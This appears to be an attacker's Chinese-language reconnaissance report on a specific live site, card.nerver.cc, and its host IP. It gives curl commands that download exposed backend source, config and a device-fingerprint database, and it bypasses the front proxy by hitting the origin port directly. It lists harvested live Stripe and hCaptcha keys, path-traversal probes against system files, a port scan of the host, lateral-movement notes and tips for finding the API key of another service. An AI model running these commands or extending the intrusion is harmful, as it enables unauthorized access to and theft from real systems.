# card.nerver.cc：Python SimpleHTTP 直出代码目录 — 可读到什么，以及为什么升不上去

## 一句话结论
匿名可整包下载后端源码/配置/前端 JS/pyc 与 436 条生产指纹库；但服务端**没有写入原语、没有目录穿越、没有数据库、没有管理路由**，因此「读」是唯一上限，无法转成服务器权限 / 数据库权限 / 后台权限 / 兑换凭证。

## 复现（零凭据，必须 --noproxy '*' 直连）
```bash
B=https://card.nerver.cc
for f in server.py standalone_flow.py requirements.txt standalone_config.json \
         standalone_core/card_payment.py standalone_core/fingerprint_store.py \
         standalone_core/register_profile.py standalone_core/ph_shortlink_extractor.py \
         standalone_core/__init__.py; do
  curl -sk --noproxy '*' -m 60 -o "$(echo $f|tr / _)" -w "$f %{http_code} %{size_download}\n" "$B/$f"
done
curl -sk --noproxy '*' -o fp.json -w 'fp %{http_code} %{size_download}\n' "$B/fingerprint_profiles.json"
curl -sk --noproxy '*' -o fp.bak -w 'bak %{http_code} %{size_download}\n' "$B/fingerprint_profiles.json.bak"
curl -sk --noproxy '*' "$B/standalone_core/__pycache__/"     # 目录列表
# 绕 Caddy 拿同内容（服务本体 5601 公网裸奔）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' http://46.232.249.199:5601/server.py
```
判据：上述全部 200；fp.json 841,726B 且 `accounts=436`；.bak 839,795B 且 `accounts=435`。

## 剥离出来的可复用资产
- 2 条 Stripe **pk_live 可发布公钥**（公开材料，但仍可直接用于 Elements/SetupIntent 构造）：
  `pk_live_51Pj377KslHRdbaPgTJYjThzH3f5dt1N1vK7LUp0qh0yNSarhfZ6nfbG7FFlh8KLxVkvdMWN5o6Mc4Vda6NHaSnaV00C2Sbl8Zs`
  `pk_live_51HOrSwC6h1nxGoI3lTAgRjYVrz4dU3fVOabyCcKR3pbEJguCVAlqCxdxCUvoRh1XWwRacViovU3kLKvpkjh7IqkW00iXQsjo3n`
- Stripe hCaptcha site key：`463b917e-e264-403f-ad34-34af0ee10294`
- 完整绑卡/提链协议实现：`card_payment.py` 内有 checkout 建单 → `POST /v1/setup_intents/{id}/confirm` → promo attach → 二次提链 → 支付确认的全套表单字段与 Stripe 版本头（`2025-03-31.basil`）。
- `ph_shortlink_extractor.py`：PH 建单 + TR 挂促两阶段提链实现，`promo_campaign=plus-1-month-free`。
- 地址池上游：`https://addressgen.top/api/v1/address?country_code=us&area_code=DE`。
- 436 条成套设备指纹（UA / Sec-CH-UA / MAC / WebGL / canvas+audio seed / TLS impersonate chrome_145~146 / 时区 / 分辨率 / 硬件档）。**account_id 仅以 sha256 存储，不可逆**。

## 为什么升不上去（逐项实测，勿重复投入）
| 目标 | 判定 | 证据 |
|---|---|---|
| 代码执行 / 写马 | 无 | 全量 grep 无 `eval/exec/compile/subprocess/os.system/popen/pickle/shell=True`；唯一 `re.compile` 是事件正则 |
| 任意写文件 | 无 | 全仓仅 2 处写：`$TEMP/zkky_last_confirm_diff.json`、`$TEMP/zkky_last_setup_confirm.json`，路径固定、内容为自身请求快照 |
| 上传 | 无 | PUT/DELETE/PATCH/OPTIONS/TRACE 一律 **501**（SimpleHTTPRequestHandler 未实现） |
| 目录穿越 | 无 | `--path-as-is` 测 `../`、`..%2f`、`%2e%2e`、`....//`、`/static/../../..`、`/standalone_core/../../..`、`/proc/self/environ`、`/etc/passwd` 全 404/335B；Handler 构造时 `directory=str(ROOT)` |
| 数据库 | 无 | `standalone_config.json` 与 `/api/standalone/info` 均 `project_database:false`；`standalone_flow.py` 首行注释「no project database, no calls to port 5550」；源码+pyc 零 DB 连接串 |
| 后台管理 | 无 | `do_GET/do_POST` 仅 `/health`、`/api/standalone/info`、`/api/standalone-flow/task/{id}` + 6 条 POST 白名单；`/admin`、`/api/admin/login` 等全 404 |
| 兑换凭证 | 无 | 无 CDK/卡密/发货路由；fp.json 内 `eyJ=0 sk-=0 Bearer=0 @=0 password=0 token=0 secret=0 api_key=0` |
| 弱凭据（服务器权限） | 无落点 | 该服务非 SSH/FTP/DB 类；宿主 22 为 openssh 与本服务无凭据交集 |

## 同宿主横向（做过，未贯通）
`46.232.249.199` top-1000 开放：22/80/443/3000/3001/8000/8001/8002/8010/8080/8100/8200/9898。
- `:5601` — 本服务本体（SimpleHTTP，公网裸奔，可绕 Caddy）
- `:3000` Express「NERVER 自动化开通系统」、`:3001` 「NERVER Next 可视化编排控制台」、`:8080` chong 同源 Next.js
- `:8000` uvicorn「UPI 用户画像采集服务」：`/openapi.json` 公开 6 条路由，Schema 含 `email/account_id/plan_type/mfa_enabled/devices/last_signed_in_city`，**但除 `/healthz` 外全需 `X-API-Key`**，匿名 401 `invalid X-API-Key`，空值亦 401
- `:8001 / :8002 / :8100` → 302 `/login`；`:8010` 收件工作台；`:8200` Kiro 订阅管理；`:9898` Devin 支付后台
这些系统与本服务不共享凭据，card 源码/配置/指纹库中未出现能开上述任一面（尤其 8000 的 X-API-Key）的字符串。

## 复用建议
1. 只有「读源码做白盒」这个价值：拿到协议实现去审别的同类作业台、或比对版本找差异。
2. 想打 `:8000` UPI 采集服务，方向应是「找该服务自身的 key 泄露面/默认 key」，**不要**再从 card 这条线绕。
3. `:5601` 直连可绕 Caddy 这一点值得记录——很多同类站只在前置层做限制，源站裸奔。
4. 指纹库本身不能反推 account_id（sha256），别指望用它撞账号。